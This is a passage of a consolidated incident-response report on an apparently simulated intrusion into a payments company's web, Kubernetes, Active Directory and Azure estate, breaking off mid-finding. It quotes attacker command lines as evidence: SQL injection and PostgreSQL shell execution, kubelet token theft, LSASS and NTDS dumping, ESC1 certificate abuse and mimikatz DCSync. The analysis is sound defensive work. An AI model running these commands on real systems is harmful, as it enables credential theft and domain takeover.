# Digital Forensics and Incident Response Report
## ARTEX vs Mizan Chain — AIR-DS-2026-001

| Field | Value |
|---|---|
| **Investigation name** | AIR-DS-2026-001 — ARTEX vs Mizan Chain |
| **Report version** | 1.1 (consolidated final — adds the network / memory / disk forensic phase and cross-source correlation) |
| **Supersedes** | v1.0 — preserved at `reporting/archive/IR_Report_v1.0.md` |
| **Attack window** | 2026-12-06T18:46Z → 2026-12-07T00:05Z (UTC; per `Azure Logs/README.md`). Wire capture 18:48Z → 23:48Z |
| **Evidence coverage** | 2026-11-30 → 2026-12-07T15:48Z (dataset); memory acquired 2026-12-07T12:25–13:05Z; disk snapshots 2026-12-07T06:33–07:31Z |
| **Environment** | Mizan Chain — corporate AD, Kubernetes payments platform, Microsoft Entra/Azure tenant |
| **Evidence repositories** | `ELK Logs/`, `Azure Logs/`, `Forensics Triage/`, `Network Logs & PCAPs/`, `Memory Dumps/`, `Forensics Image/` (all read-only) |
| **Evidence planes** | **6** — forwarded telemetry · on-disk triage · cloud logs · network PCAPs · memory images · full-disk images (+ cross-source correlation) |
| **Classification** | Not specified in the source material |
| **Prepared by** | Digital Forensics and Incident Response |

> This is the single consolidated DFIR deliverable for AIR-DS-2026-001. It is **self-contained for the
> findings**: every significant finding, the attack chain, the master timeline, the entity and ATT&CK
> assessments, the impact, the control assessment, the limitations and the recommendations are stated
> here, while per-claim provenance remains preserved in the investigation tree. Traceability
> to the underlying evidence is provided through report-local references `[EVID-nnn]`, resolved in
> **Appendix A**. The original investigation artefacts (`findings.md`, `timeline.md`, `report.md`,
> `attack_mapping.md`, `entity_inventory.md`, `data_sources.md`, `queries.md`) and the additional-phase
> artefacts (`network_forensics/`, `memory_forensics/`, `disk_forensics/`, `correlation/`) are preserved
> and are cited here, not replaced. Original finding IDs (F0–F28; NF/MF/DF/C/D) are preserved verbatim.

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Investigation Overview and Objectives](#2-investigation-overview-and-objectives)
3. [Evidence Sources and Coverage](#3-evidence-sources-and-coverage)
4. [Investigation Findings](#4-investigation-findings)
5. [Attack Chain Reconstruction](#5-attack-chain-reconstruction)
6. [Master Incident Timeline](#6-master-incident-timeline)
    - [6.1 Additional-phase timeline (network / memory / disk / correlation)](#61-additional-phase-timeline-network--memory--disk--correlation)
7. [Entity Inventory and Consolidated Indicators](#7-entity-inventory-and-consolidated-indicators)
8. [MITRE ATT&CK Mapping](#8-mitre-attck-mapping)
9. [Impact Assessment](#9-impact-assessment)
10. [Detection and Control Assessment](#10-detection-and-control-assessment)
11. [Objectives — Validation](#11-objectives--validation)
12. [Limitations and Evidence Gaps](#12-limitations-and-evidence-gaps)
13. [Recommendations](#13-recommendations)
14. [Conclusion](#14-conclusion)
15. [Appendices](#15-appendices)
    - [Appendix A — Evidence Reference Index](#appendix-a--evidence-reference-index)
    - [Appendix B — Objective and Question Validation](#appendix-b--objective-and-question-validation)
    - [Appendix C — Data-Source Inventory](#appendix-c--data-source-inventory)
    - [Appendix D — Reproducible Queries and Commands](#appendix-d--reproducible-queries-and-commands)
    - [Appendix E — Glossary](#appendix-e--glossary)
    - [Appendix F — Additional-phase finding register](#appendix-f--additional-phase-finding-register-nf--mf--df--c--d)

---

## 1. Executive Summary

An external operator (C2 `37.27.52.19` = `artex.agenticir.si`) exploited the Internet-facing **MizanPay**
application and escalated to **complete compromise of the corporate Active Directory, the Kubernetes
payments platform, and the Microsoft Entra tenant**. Every stage of the intrusion was completed; the
actor achieved all objectives.

The intrusion began with SQL injection on the MizanPay tracking endpoint (`/Track.aspx?ref=`), which
reached **PostgreSQL `COPY … FROM PROGRAM` command execution** on the database host `lnx01`. From there
the actor:

1. abused an **exposed kubelet API (TCP 10250)** and a world-readable **deployment kubeconfig**
   (`/opt/mizan-deploy/kubeconfig`) to harvest **every payment-service secret**;
2. obtained the **`svc_settle`** service-account credential and pivoted into Active Directory;
3. used an **AD CS ESC1** misconfiguration to mint a certificate for a domain admin, then performed
   **PKINIT** and obtained the domain secrets — **remote DCSync failed (RPC 1825)**, but a **local
   SYSTEM DCSync on `dc01` succeeded**, taking `krbtgt` and `adm.r.cruz`;
4. abused a **`MizanPay-Deploy` service principal holding Virtual Machine Contributor** to run
   SYSTEM-level PowerShell across the whole VM fleet via **Azure Run Command** (1,646 actions), dumping
   registry hives, LSASS and NTDS.dit;
5. **exfiltrated NTDS.dit (100,663,296 B)** through a web shell and staged/encoded the Kubernetes payment
   secrets; and
6. escalated in Entra ID by **adding two identities to Global Administrator outside PIM** and
   backdooring cloud applications.

The lab's **965 ELK alerts across 16 rules** covered the AD CS / PKINIT / DCSync-adjacent / egress /
cloud-sign-in phases, but **no rule named the initial-access upload/web-shell, the PostgreSQL RCE, or
the Azure Run Command abuse**. Those stages were, however, **independently detected on the endpoints by
Microsoft Defender for Endpoint (MDE)** — which named the web shell, the database-service shell
execution, the RunCommand delivery, the AD CS/mimikatz tooling, the "potato" privilege-escalation tools
and browser/DPAPI theft. Critically, **nothing was blocked**: across the full MDE window every detection
carried `detectionStatus=Detected` with `action=null`, and **zero prevention events** were recorded. The
failure was therefore **SIEM rule coverage and response enablement**, not endpoint visibility.

The **per-host endpoint triage** (`Forensics Triage/extracted/`) independently confirms the whole chain
**on disk** — Prefetch/Amcache tool-execution with hashes, the `$MFT`/`$UsnJrnl` staging timeline, and
**verbatim command lines** in host event logs (including the `Rubeus` → `mk.exe "lsadump::dcsync …
/user:krbtgt"` DCSync). It also shows the actor left **no durable host persistence**, deliberately
re-entering the fleet through Azure Run Command and the compromised service principal instead. The only
durable foothold is a **poisoned Kubernetes production image** (`settlement-engine:1.4.0`) that
re-executes an exfiltration payload hourly.

The **Azure cloud corpus** (`Azure Logs/`) supplies the cloud-native counterpart and adds material
scope: the WAF logged **112,185 attack signatures from the C2** and the stacked-query SQLi that
self-elevated a portal admin; the `MizanPay-Deploy` SP issued **1,646 RunCommands from the C2 and then
deleted the extension state**; the actor **password-sprayed Entra (locking `e.costa`)**, entered via
`helpdesk.temp`'s plaintext AD-`Description` password, created a **backdoor app (`pentest-i200-test`)**,
added **two permanent Global Admins outside PIM**, and **backdoored the `SIM-Vendor` connector app**.
Key Vault secret reads then enabled the **download of exactly six backup blobs** from `stmizanbackups`.
**No Microsoft 365 mailbox exfiltration** occurred (an explicit negative).

The **additional forensic phase** added three further evidence planes — **22/22 network captures**,
**11 Windows memory images + 4 Linux process archives**, and **8 full-disk images** — plus a
**cross-source correlation** layer. It **independently corroborated the whole chain** (29 of 35 checks
fully corroborated) and proved several elements that were previously inference: the **CA-side ESC1
issuance**, a **second, independent Azure RunCommand pivot on `fs01`**, an **interactive RDP
side-session**, **hybrid-identity abuse executed** (the AAD Connect Provisioning Agent restarted and a
new Entra app credential added), and the business objective realised end-to-end — the
Treasury/Finance/HR/IT data harvested into **`loot.zip` (2,462,555 B)** and uploaded at 23:55:46Z. It
also corrected a previously ambiguous point: the **local SYSTEM DCSync on `dc01` succeeded**, so a
**`krbtgt` reset is mandatory**. One material contradiction is preserved and reported — a `cloudadmin`
ROPC command line was observed, but the credential was invalid (`50126`) throughout.

**Bottom line:** a low-complexity external intrusion achieved full domain, cluster and tenant
compromise in roughly five hours, was **detected at almost every stage but never blocked**, and left a
durable foothold in a production container image plus persistent Entra backdoors. Containment must
address the **cloud identities and the Run Command channel**, not host artefacts alone.

---

## 2. Investigation Overview and Objectives

### 2.1 Nature of the incident
This is a **laboratory / adversary-simulation dataset**. The attack window documented in the sibling
`Azure Logs/README.md` is **2026-12-06T18:46Z → 2026-12-07T00:05Z**, matching the first and last
malicious activity observed in the evidence. Findings are stated as observed attacker behaviour; the
"attacker" is understood to be a simulated operator (ARTEX) acting within the documented
attack window.

### 2.2 Objectives
The investigation addressed ten objectives (reproduced below and
validated in §11 / Appendix B):

1. Establish the evidence and timeline.
2. Initial access: WAF → IIS → API → database.
3. Kubernetes compromise and first domain credential.
4. AD compromise, refused DCSync, and certificate escalation.
5. Azure Run Command and domain hash acquisition.
6. ws01 credential theft and lateral movement.
7. Entra ID Global Administrator escalation.
8. Sensitive data access and exfiltration.
9. Detection coverage and incident timeline.
10. Final IR briefing and evidence gaps.

### 2.3 Methodology
- **Read-only, filesystem-native analysis.** All evidence repositories were treated as read-only. No
  live Elasticsearch/Kibana was used; no ingest, restore or mutation was performed.
- **Six independent evidence planes** were correlated: (a) agent-forwarded telemetry in `ELK Logs/`
  (47 data streams, 24,139,154 documents, ~70.4 GB); (b) **on-disk endpoint triage** in
  `Forensics Triage/extracted/` (20 collections); (c) **cloud-native logs** in `Azure Logs/`
  (~25 GB — Sentinel, Defender XDR, Entra ID, Microsoft 365, Azure Activity/ARM); (d) **network
  captures** in `Network Logs & PCAPs/` (22/22 captures, ~26 GB, with shipped Zeek and Suricata output);
  (e) **physical/process memory** in `Memory Dumps/` (11 Windows images + 4 Linux process archives); and
  (f) **full-disk images** in `Forensics Image/` (8 hosts staged). A cross-source **correlation** step
  (C-01…C-35, with disagreements D-01…D-10) reconciles the planes against each other and against the
  prior findings.
- **Window extraction.** A per-stream incident-window slice (2026-12-06T18:00Z → 2026-12-07T04:00Z) was
  produced under `derived/window/` with full provenance (`_evidence_file`, `_line`, `_id`, `_index`).
- **Evidence taxonomy.** Every claim is classified as **directly observed**, **corroborated** (≥2
  independent sources), **analytical inference**, **unconfirmed**, or **contradicted** (§4, §12).
- **Traceability.** Every significant technical claim carries a report-local evidence reference
  `[EVID-nnn]` resolved in Appendix A to the original stream, file and (where captured) line / `_id`.

### 2.4 Authorities, scope and exclusions
- **In scope (analysed):** `ELK Logs/ELASTIC-LIVE-20261207/`, `Forensics Triage/extracted/`,
  `Azure Logs/`, **`Network Logs & PCAPs/`**, **`Memory Dumps/`** and **`Forensics Image/`**. All six
  evidence repositories are analysed in this version (v1.1); per-plane coverage is in §3.
- **Scope limitations that remain (recorded in §12, not silently dropped):** the ws01–ws07 disk images
  were downloaded but **not staged** (their activity is evidenced from memory, the wire and the web01
  exfil drop); Windows memory images are **strings-only for web01 and ca01** and each ~3 MiB short; Linux
  full-RAM capture was blocked by kernel lockdown; and there are capture rollover gaps. These are
  **limitations within an analysed scope**, not absent evidence.
- **Credential handling:** the fact that specific credentials were exposed is reported; **credential
  values (passwords, hashes, tokens, secrets) are deliberately not reproduced** in this report.

---

## 3. Evidence Sources and Coverage

Six independent evidence planes were analysed. Full per-stream counts are in Appendix C and in the
preserved `investigation/data_sources.md`. The first three (ELK, triage, cloud) are the planes the v1.0
report used; the additional three (network, memory, disk) and the correlation layer were added in the
later forensic phase (v1.1).

### 3.1 Agent-forwarded telemetry — `ELK Logs/`
- **47 data streams** (event + metrics), **24,139,154 documents**, **~70.4 GB**, as NDJSON (one
  Elasticsearch hit per line; outer keys `_index`, `_id`, `_source`). Source root:
  `ELK Logs/ELASTIC-LIVE-20261207/events/`. `[EVID-100]`
- **Coverage:** 2026-11-30 → 2026-12-07T15:48Z. Incident window slice: 2026-12-06T18:00Z → 2026-12-07T04:00Z.
- **Highest-value streams:** `logs-system.security` (AD/Kerberos/AD CS), `logs-windows.sysmon_operational`,
  `logs-windows.powershell_operational` (RunCommand 4104 script bodies), `logs-auditd.log` (lnx01),
  `logs-k8s.audit`, `logs-azure.application_gateway`, `logs-iis.access`, `logs-mizanpay.upload`,
  `logs-mizan_egress.proxy`, `logs-microsoft_defender_endpoint.log` (322,818 docs), plus
  `security-alerts.ndjson` (965 lab alerts / 16 rules).
- **Known coverage gaps in the dataset:** `logs-mizan_dc.dns_audit` ends 2026-12-06T18:49Z;
  `logs-mizanpay.app` has no incident-window data (ends 2026-11-30); `logs-azure.provisioning` has no
  window records (only the 2026-12-05 logical pre-stage). `[EVID-101][EVID-102][EVID-103]`

### 3.2 On-disk endpoint triage — `Forensics Triage/extracted/`
- **20 collections:** 11 Windows KAPE collections, 5 Windows metadata sets, and 4 Linux/k8s/egress
  collections; ~7.4 GB. `[EVID-105]`
- **Artefacts used:** Prefetch (decoded last-run times), `Amcache.hve`, `$MFT`/`$UsnJrnl`, Registry
  hives (persistence/Defender), Security/Sysmon `.evtx`, Defender `MPLog`.
- **Collection gaps:** **dc01 has zero `.evtx`** collected (`evtx=0`) — compensated by agent-forwarded
  telemetry; ws04 Prefetch absent/unmatched; `Amcache.hve` absent on ca01/ws05. `[EVID-104]`

### 3.3 Cloud-native logs — `Azure Logs/`
- **~25 GB** across the Sentinel workspace `law-mizan-soc` (35 tables), the earlier
  `law-agenticir-mizan-tenant` workspace (10 tables), Defender XDR advanced hunting (28 tables), Entra ID
  audit/sign-in, Microsoft 365 (OfficeActivity/Purview UAL/Exchange), Azure Activity Log, an ARM state
  snapshot and archived diagnostic blobs.
- **Coverage:** Sentinel 2026-12-06T02:00Z → 2026-12-07T08:00Z; Defender XDR from 2026-12-05; M365 audit
  from 2026-12-06.
- **Known gaps (recorded, not silent):** `SecurityAlert`/`SecurityIncident` (Sentinel) and
  `AlertInfo`/`AlertEvidence` (Defender XDR) are **not in this release**; raw VNet flow-log blobs were
  not collected (only `NTA*` Traffic Analytics). `[EVID-270]`

### 3.4 Network captures — `Network Logs & PCAPs/`
- **22/22 captures parsed** — 19 run captures (set `20261206T1848Z`) plus 3 pre-run baseline captures
  (set `20261206T0410Z`), **~26 GB**, SHA-256-verified against the manifest. Each capture ships
  **Zeek** (406 files) and **Suricata** (76 files) output. `[EVID-300]`
- **Coverage:** the run set covers **all 15 hosts** (ca01, dc01, egress01 ×3 rollover files, fs01,
  k8s01, k8s02 ×2, lnx01 ×2, web01, ws01–ws07); the baseline set covers egress01/k8s01/lnx01.
- **Highest-value content:** the attacker SQLi/upload web traffic (web01 `http.log`), the PostgreSQL RCE
  and kubelet `:10250` flows (lnx01), the egress-proxy flows (egress01), and the shipped Suricata
  detections (curl-to-IP, `.tgz` download, WinRM).
- **Coverage limits:** capture began **18:48Z** (the first portal request, 18:46:01Z, is not on the wire)
  and ended 23:48Z on 13 hosts (lnx01 00:41Z, k8s02 01:34Z); rollover breaks exist (egress01
  20:22:10→20:27:42 and 21:13:07→21:17:05; lnx01 20:28:36→20:34:08; k8s02 20:31:15→20:34:11). App-Gateway
  egress obscures the true external destination of web-side traffic. `[EVID-301]`

### 3.5 Memory images — `Memory Dumps/`
- **11 Windows physical-memory images** (web01, ca01, dc01, fs01, ws01–ws07) plus **4 Linux process-memory
  archives (11 process dumps)**; Volatility 3.2.28.2. Collection window 2026-12-07T12:25–13:05Z. `[EVID-340]`
- **Coverage:** structural plugins (pslist / pstree / cmdline / malfind / svcscan) were run for
  **ws01, dc01 and fs01**; the **`strings` IOC sweep covers all 11** Windows images. Linux captures are
  per-process address spaces (full RAM was blocked by kernel `lockdown=integrity`).
- **Coverage limits:** `netscan` returns no rows on dc01/fs01; `hashdump`/`lsadump`/`yarascan` are
  unavailable (Crypto/YARA absent), so **no credential-value recovery from Windows memory is claimed**;
  web01 and ca01 are **strings-only**; each Windows image is ~3 MiB short (padded read-only view). `[EVID-341]`

### 3.6 Full-disk images — `Forensics Image/`
- **8 OS-disk images analysed** (lnx01, web01, k8s01, k8s02, egress01, ca01, dc01, fs01); SHA-256 matched
  to the manifest; read-only `libguestfs` pipeline. `[EVID-380]`
- **Scope skip:** the ws01–ws07 disks (~136 GiB each) were downloaded but **not staged**; their activity
  is evidenced from memory (MF-14/MF-19), the wire (NF) and the web01 exfil drop (DF-22).
- **Coverage limits:** no `$MFT` timeline anywhere (mtime-dominated); no unallocated-space carving;
  credential values are not recorded; dc01's live `F:` NTDS/SYSVOL volume is a separate data disk not in
  the image; fs01 `Security.evtx` was parsed selectively (EID-filtered). `[EVID-381]`

### 3.7 Correlation and confidence model
The chain is **corroborated at every stage across ≥2 independent sources** — now drawn from six planes
(forwarded telemetry, on-disk triage, cloud logs, network PCAPs, memory images, full-disk images) or from
process + disk + detection. Confidence is HIGH for the chain as a whole. A cross-source **correlation
matrix** (C-01…C-35) with a **disagreements register** (D-01…D-10) records the verdict for each element
(§4.10); the single material **contradiction** (the `cloudadmin` ROPC credential) is preserved and
reported in §4.5, §4.10 and §12.

---

## 4. Investigation Findings

Findings are grouped by kill-chain stage. Each finding preserves its **original ID** from
`investigation/findings.md`, states its **assessment** (CONFIRMED / PARTIALLY CONFIRMED / UNCONFIRMED /
CONTRADICTED / NOT OBSERVABLE), **confidence** (HIGH/MEDIUM/LOW), the **evidence**, **timeline**,
**impact** and **limitations**. "Severity" is only stated where it is established by the evidence.

### 4.1 Initial Access and Application Compromise

#### F1 — Initial access: WAF → IIS → upload → web shell
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Description:** External initial access via the public KYC upload endpoint plus an extension-filter
  bypass, followed by web-shell command execution as the MizanPay service identity.
- **Technical analysis:** The Application Gateway received **137,329 requests from `37.27.52.19`** in the
  window — the only external client (the only other client was the gateway's own `20.240.246.0`).
  **84,668 requests to `/admin/Default.aspx`** (HTTP 200) between 19:03:19 and 19:21:26 indicate admin
  path brute-force (App-Gateway vantage; the IIS host-side count of `/admin/Default.aspx` HTTP-200s is
  21,167 — a different vantage, and the attribution of the burst is **contested** between an attacker
  scan and a gateway health-probe / lab load generator, see §4.10/§12). **SQL injection** via `/Track.aspx?ref=…` (routed to `mizanpay-api` `/api/track`)
  delivered thousands of `UNION SELECT … FROM artex_out` payloads and stacked-query **`COPY … FROM
  PROGRAM 'sh -c "sh /tmp/pl.sh …"'`** (PostgreSQL RCE on the DB backend); 1,588 distinct payloads.
  The uploader's own decision engine shows the bypass: `pp.exe` (sha256 `441cb057…`) **rejected** at
  20:53:08, then `pp.jpg` with the **same sha256** **accepted** at 20:53:12; `.ASHX` files
  (`srv.ASHX`, `srv2.ASHX`, `f.ASHX` sha256 `c9c51c0e…`) were all accepted. Web shells (`f/g/s/srv/srv2/
  put/sh.ASHX`) and tools (`mk.exe`, `mk2.exe`, `mkx.exe`, `ps.exe`, `Certify.exe`, `Rubeus.exe`) were
  dropped under `/uploads/kyc/CUS-777777/`. The web-shell command interface is visible in IIS access
  logs: `f.ASHX?p=…` (file read/download), `put.ASHX?p=…` (file write), `sh.ASHX?c=…` (command exec).
  A pre-cursor probe from **`10.10.1.30` (lnx01)** at 18:30:12 (`t.aspx`, `curl/8.5.0`) was rejected,
  tying lnx01 to the same actor (see F3). `[EVID-010][EVID-011][EVID-012][EVID-013][EVID-014]`
- **Evidence:** `logs-azure.application_gateway-mizan.window.jsonl`; `logs-iis.access-mizan.window.jsonl`;
  `logs-mizanpay.upload-mizan.window.jsonl`; `evidence/iis_webshell.jsonl`;
  `derived/appgw_attacker_uris.txt`. `[EVID-010]–[EVID-015]`
- **Timeline:** 18:30 pre-cursor probe (lnx01); 19:03–19:21 `/admin/Default.aspx` brute-force; 19:13–19:26
  SQLi `artex_out`; 19:51–20:16 `.ASHX` drops; 20:53 extension-filter bypass.
- **Impact:** Initial foothold on the Internet-facing web tier as `IIS APPPOOL\MizanPay`.
- **Limitations:** The exact first accepted upload that yielded interactive command execution is inferred
  from the IIS access-log sequence; the application's server-side upload code was not in scope.

#### F2 — Web-host compromise and credential theft (web01)
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Description:** The web host was fully compromised; LSASS dumping, credential reuse and pass-the-hash
  were performed from it, and its Azure managed identity was targeted.
- **Technical analysis:** web01 Sysmon shows web-shell-driven execution under `MizanPay` (parent
  `w3wp.exe`): `19:40:56` `cmd /c whoami /groups & net localgroup Administrators & dir C:\Temp & where
  mimikatz.exe`; `19:41:09` `rundll32 comsvcs.dll, MiniDump 960 C:\Temp\l.dmp full` (LSASS dump attempt);
  `19:41:06` `net use \\web01\C$ /user:MIZAN\svc_settle …` (reuse of the `svc_settle` credential). Azure
  RunCommand scripts on web01 (run as `MIZAN\SYSTEM`) drove the domain attack: `script12/14/15`
  `mk.exe privilege::debug "sekurlsa::pth /user:adm.r.cruz /domain:corp.mizanchain.com /ntlm:…"` —
  **pass-the-hash as `adm.r.cruz`**; `pth.bat` writes a marker to `\\dc01\C$\Windows\Temp\…`, runs
  `sc \\dc01 query` and `reg query \\dc01\…` (validated admin access to dc01). `script26` (00:01:02)
  requests `http://169.254.169.254/metadata/identity/oauth2/token` for ARM and Key Vault and performs an
  LDAPS bind to `dc01:636` — **managed-identity theft**. `[EVID-020][EVID-021][EVID-023]`
- **Evidence:** `evidence/sysmon_attacker_procs.jsonl`; `evidence/ps_attacker_scripts.jsonl`;
  `evidence/security_4648_explicit.jsonl`; MDE detections `[EVID-024]`.
- **Timeline:** 19:40:56 reconnaissance; 19:41:06 `svc_settle` reuse; 19:41:09 LSASS dump; 20:35–20:37
  pass-the-hash as `adm.r.cruz`; 00:01:02 IMDS token theft.
- **Impact:** The web tier became the operator's staging and pivot host, and its cloud identity was
  targeted.
- **Limitations:** Whether the LSASS dump of `w3wp` yielded usable material is not directly provable from
  telemetry (the dump file is not parsed here).

#### F23 — WAF/upload edge evidence of the initial-access chain (cloud corroboration)
- **Assessment:** CONFIRMED (corroborates F1). **Confidence:** HIGH.
- **Technical analysis:** Application Gateway WAF (`OperationName=ApplicationGatewayFirewall`) recorded
  **112,380 rule events, 112,185 from `37.27.52.19`** — the C2 is the *only* source of WAF-signature
  traffic. Action split **`Matched` 109,173 / `Detected` 3,012** — i.e. **WAF in Detection mode, not
  Prevention**, which is why the exploit succeeded. Peak load ≈ **44,000 events/minute at 19:00Z**.
  Fired rule files include **`SQLI.conf`, `RCE.conf`, `PROTOCOL-ENFORCEMENT.conf`**. The SQLi at
  19:02:59–19:03:19 is captured verbatim: `… ; UPDATE admin_users SET role='admin' WHERE
  username='support' ; …`. The upload decision log (`MizanUpload_CL`) records the SHA-256 and
  accept/reject for every KYC upload: the filter was defeated by **casing** (`qa-probe.aspx` rejected →
  `qa-probe.ASPX`/`.Aspx` accepted) and by **`.jpg`-wrapping** of executables (`mk.jpg`/`mk.exe` share
  sha256 `61c0810a…`; `pp.jpg`/`pp.exe` share `441cb057…`). `[EVID-016][EVID-230]`
- **Evidence:** `Azure Logs/law-mizan-soc/AGWFirewallLogs.jsonl` (lines 1136/1145/1147);
  `Azure Logs/law-mizan-soc/MizanUpload_CL.jsonl`; `evidence/azure_uploads.txt`.
- **Impact:** Confirms the edge exploit chain and shows the WAF was **detecting but not preventing**.
- **Limitations:** `MizanUpload_CL` reflects the application's own decision log; the underlying upload
  validation code was not in scope.

### 4.2 Kubernetes Compromise

#### F22 — Supply-chain container-registry image poisoning (Kubernetes)
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Description:** The actor poisoned the **production** payments image
  `registry.corp.mizanchain.com:30500/mizan/settlement-engine:1.4.0` with an exfiltration payload — the
  only durable foothold in the intrusion.
- **Technical analysis:** From lnx01 the actor reached the internal registry (= `10.10.3.11:30500`, a
  NodePort on k8s02), anonymously (`GET /v2/_catalog`), and appended three tampered layers via
  `PUT /v2/mizan/settlement-engine/manifests/1.4.0` at **23:34:00Z**, **23:36:00Z** and **23:38:00Z**
  (`COPY app/settle.py # hijack layer (pentest)`), changing the top-layer `diff_id` each time. The
  injected `/app/settle.py` (`hj/app/settle.py`) prints `HIJACK-MARKER-v2`, then **base64-dumps every
  file under `/keys/*`** (the mounted `settlement-bank` secret: `bank_sftp_ed25519`,
  `payment_signing.pem`), the full process environment, and the Kubernetes service-account token. A
  probe pod `pentest-hijack-check` in `payments` verified execution, and the k8s02 `settlement-engine`
  pod then re-executes `HIJACK-MARKER-v2` **hourly** (2026-12-07 04:15/05:15/06:15). `[EVID-220][EVID-221][EVID-222][EVID-223]`
- **Evidence:** `evidence/lnx01_attacker_workspace.txt`; `evidence/lnx01_c2_download_and_stragglers.txt`;
  `evidence/k8s_egress_triage.txt`; `evidence/lnx01_scripts.txt`.
- **Timeline:** 23:32–23:38 image pushes + probe pod; hourly re-execution from 12-07 04:15.
- **Impact:** Code-execution persistence inside the payments platform; every pod pulling the image
  exfiltrates signing/bank keys and its SA token.
- **Limitations:** The registry's own audit log was not in the release; the manifest history is
  reconstructed from the pulled image config and the operator's registry commands.

#### F3 — Kubernetes compromise and first domain credential
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Description:** The SQLi→PostgreSQL RCE gave a foothold as `postgres` on **lnx01**, from which the
  actor abused an exposed kubelet API to exec into pods, stole service-account tokens, read the
  world-readable deployment kubeconfig, harvested all payment secrets (including `settlement-ad` →
  `svc_settle`), and performed LDAP reconnaissance against dc01.
- **Technical analysis:** Every lnx01 attacker command in the window ran as **UID `postgres`** (auditd
  SYSCALL/EXECVE join; 306,298 postgres-owned execs) — so the `COPY … FROM PROGRAM` ran shell commands on
  the DB host, not merely inside the database. At **19:13:03** the actor port-scanned
  `10.10.3.1–11:10250` (508 `nc` checks), then used the kubelet **`/run`** endpoint to execute commands
  inside pods on k8s02: `19:14:25` `POST https://10.10.3.11:10250/run/kyc/kyc-docs-…/kyc?cmd=id`;
  `19:14:37` `…/run/payments/settlement-engine-…/settle?cmd=id; ls -la /keys`;
  `19:14:45` `…/run/payments/mizanpay-api-…/api?cmd=id` and `cmd=env`; `19:15:34`/`19:15:52`/`19:17:24`
  `…/run/…?cmd=cat /var/run/secrets/kubernetes.io/serviceaccount/token` (**SA token theft**); `19:25:47`/
  `20:15:01` `cmd=sh -c cat /keys/*; echo ===ENV; env` (**read the mounted `settlement-ad` key
  material**). 313 kubelet `/run` execs total. The operator then used `/opt/mizan-deploy/kubeconfig`
  (`cat`, `head -30`, `grep token`, `stat -c %a`) and the `payments/deployer` service-account token to
  run `kubectl get ns/pods -A -o wide/nodes -o wide`, `auth can-i --list`, and bulk secret reads —
  `settlement-ad`, `mizanpay-db`, `payout-partners`, `payment-providers`, `merchant-acquiring`,
  `fx-rates-provider`, `mizanpay-api-keys`, `settlement-bank`, `deployer-token` (the last read at
  **19:18:59.550Z**). Cross-namespace lists (`kube-system`/`kyc`/`default`/`argocd`) return **403**,
  confirming a namespace-scoped but powerful `deployer` role. LDAP reconnaissance with `/tmp/ld.py`
  against `dc01:636` (bind as `MIZAN\svc_settle`, once as `MIZAN\helpdesk.temp`) enumerated domain info,
  privileged groups, SPNs, `DONT_REQ_PREAUTH` accounts, LAPS/gMSA attributes and trusted domains. The
  first domain credential — **`svc_settle`** — came from the `settlement-ad` secret. Collection staging
  at 23:59:14–23:59:17 base64-encoded every dumped secret (`base64 -w0 sec/<ns>__<secret>.txt` then
  `cat sec/*.b64`). `[EVID-030][EVID-031][EVID-032][EVID-033][EVID-034][EVID-035][EVID-036]`
- **Evidence:** `logs-auditd.log-mizan.window.jsonl`; `logs-k8s.audit-mizan.window.jsonl`;
  `evidence/auditd_attacker_cmds.txt`; `evidence/lnx01_k8s_pivot.txt`; `evidence/lnx01_secrets_and_loot.txt`;
  `evidence/lnx01_scripts.txt`.
- **Timeline:** 19:13:03 kubelet port-scan; 19:14–19:17 pod exec + SA token theft; 19:18:56–19:20 bulk
  secret reads; 19:24 LDAP recon; 23:59 secret staging.
- **Impact:** Full theft of the payment-service secret set and the pivot from container/cloud into AD.
- **Limitations:** The exact RBAC binding of the `deployer` role is inferred from the 403/200 pattern;
  cluster RBAC manifests were not in scope.

### 4.3 Active Directory and AD CS Escalation

#### F4 — Active Directory compromise — DCSync, refused/partial replication, certificate escalation
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Description:** Full AD compromise — `svc_settle` → ESC1 certificate with an arbitrary subject → PKINIT
  as `adm.r.cruz` → DCSync of `krbtgt`/`adm.r.cruz` → pass-the-ticket on dc01/ca01.
- **Technical analysis:**
  - **Credential material recovered:** `svc_settle` (from F3); `adm.r.cruz` NTLM hash and later cleartext;
    `svc_deploy` (LDAPS bind from web01, 00:01); `helpdesk.temp` (LDAP bind); `krbtgt` (DCSync target).
  - **DCSync (event 4662 with replication control-access GUIDs):** `svc_settle` at `19:47:05.208Z` and
    `19:50:51.360Z`, and `WEB01$` at `19:48:38.352Z`, exercised only **DS-Replication-Get-Changes**
    (`1131f6aa…`) — i.e. the DCSync was **refused/limited** for the low-privileged principals. The later
    on-host `dc01$` (SYSTEM) requests at `20:55:45.017Z` and `20:56:29.595Z` exercised
    **Get-Changes-All** (`1131f6ad…`) and **Get-Changes-In-Filtered-Set** (`89e95b76…`) — the full-DCSync
    form that yields `krbtgt` and all secrets. Baseline benign replication (`dc01$` hourly, gMSA
    self-read) was excluded.
  - **AD CS ESC1** (events 4886/4887 on ca01): requester always **`MIZAN\svc_settle`**, template
    **`MizanVPNUser`**, disposition `CR_DISP_ISSUED` — four issuances: `20:33:29` `CN=adm.r.cruz`
    (serial `…0009`); `20:53:58` `CN=adm.r.cruz` (`…000a`); `21:00:53` `CN=adm.r.cruz` (`…000b`);
    `21:02:28` `CN=Renzon Cruz (admin)` with SAN `adm.r.cruz@mizanchain.com` (`…000c`). The requester
    supplied an arbitrary subject/SAN — classic ESC1.
  - **PKINIT and pass-the-ticket:** `21:03:01.867Z` `adm.r.cruz` obtained a TGT by certificate (4768
    `PreAuthType=16`) from `10.10.1.10`, following `Rubeus asktgt /user:adm.r.cruz /certificate:ad4.pfx`
    at 21:03:00. On dc01 (parent `script19.ps1`/`job.ps1`): `20:25:01–20:25:02` `reg save
    hklm\{sam,security,system}`, `rundll32 comsvcs.dll MiniDump <lsass> …`, `ntdsutil "ac i ntds" ifm
    "create full C:\Temp\artx\ifm"`; `20:25:15` `net share artx=… /grant:Everyone,READ`; `20:53:57–21:04:03`
    `Certify.exe request … --template MizanVPNUser --subject CN=adm.r.cruz`; `Rubeus asktgt …`;
    `mk.exe "lsadump::dcsync /user:krbtgt …"`. On ca01 `21:09:10–21:10:27`: `Rubeus ptt /ticket:adm.kirbi`,
